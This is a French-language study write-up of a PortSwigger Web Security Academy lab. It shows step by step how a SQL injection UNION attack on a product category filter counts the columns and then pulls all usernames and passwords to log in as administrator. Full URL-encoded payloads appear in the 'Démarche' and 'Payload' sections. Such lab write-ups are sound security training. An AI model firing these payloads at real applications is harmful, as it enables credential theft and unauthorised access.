---
type: writeup
plateforme: PortSwigger
sujet: "[[SQL injection]]"
niveau: apprentice
difficulte: apprentice
statut: termine
aide: seul
date: 2026-11-03
tags:
  - type/writeup
  - portswigger
---
# Retrieving data from other tables

> [!question] Objectif du lab
> This lab contains a SQL injection vulnerability in the product category filter. The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables. To construct such an attack, you need to combine some of the techniques you learned in previous labs. 
> 
> The database contains a different table called `users`, with columns called `username` and `password`. 
> 
> To solve the lab, perform a SQL injection UNION attack that retrieves all usernames and passwords, and use the information to log in as the `administrator` user.

## 1. Analyse
- **Fonctionnalité ciblée** : Le filtre de catégorie et précisément la table users pour récupérer les informations admin.
- **Point d'entrée / paramètre** : Categorie filter 
- **Hypothèse** : On va dabord chercher le nombre de colonne avec ORDER BY ou bien Null, puis on va faire un select de ce qsui nous intéresse

## 2. Démarche
On test dabord avec un order by 2
```http
https://0ab30028045dcf9d803e6c3700600089.web-security-academy.net/filter?category=Lifestyle%27UNION%20ORDER%20BY%202%20--;
```
Le `ORDER BY ` n'a rien donné j'ai essayer jusqu'a 4. 
Je passer donc au SELECT Null je test avec 2 et cela semble marcher : 
```http
https://0ab30028045dcf9d803e6c3700600089.web-security-academy.net/filter?category=Lifestyle%27UNION%20Select%20Null,%20Null%20--
```

On connais la table et le noms des champs on peut donc récupérer les infos avec :
```SQL
Select username, password FROM users
```

```http
https://0ab30028045dcf9d803e6c3700600089.web-security-academy.net/filter?category=Lifestyle%27UNION%20Select%20username,%20password%20FROM%20users--
```
Et la requête de retour nous donne le mots de passe administrateur : 
![[Pasted image 20261103202648.png]]
## 3. Payload / exploit final
```
https://0ab30028045dcf9d803e6c3700600089.web-security-academy.net/filter?category=Lifestyle%27UNION%20Select%20Null,%20Null%20--
```
Puis : 
```http
https://0ab30028045dcf9d803e6c3700600089.web-security-academy.net/filter?category=Lifestyle%27UNION%20Select%20username,%20password%20FROM%20users--
```
## 4. Pourquoi ça marche
<!-- l'explication côté serveur, avec tes mots -->
ça marche car l'application applique le filtre mais ne vérifie pas les entrées utilisateur, elle ne sont pas filtrer donc le code SQL est interpréter. 

## 5. Ce que j'ai appris
- 
- [ ] Note [[SQL injection]] enrichie (variante, payload, détection)
- [ ] 1-2 flashcards ajoutées

> [!info] Propriété `aide` : `seul` · `indice` · `solution` — sois honnête, les labs non faits seul reviennent dans « À refaire » sur [[PortSwigger]].

## Flashcards
#flashcards/web

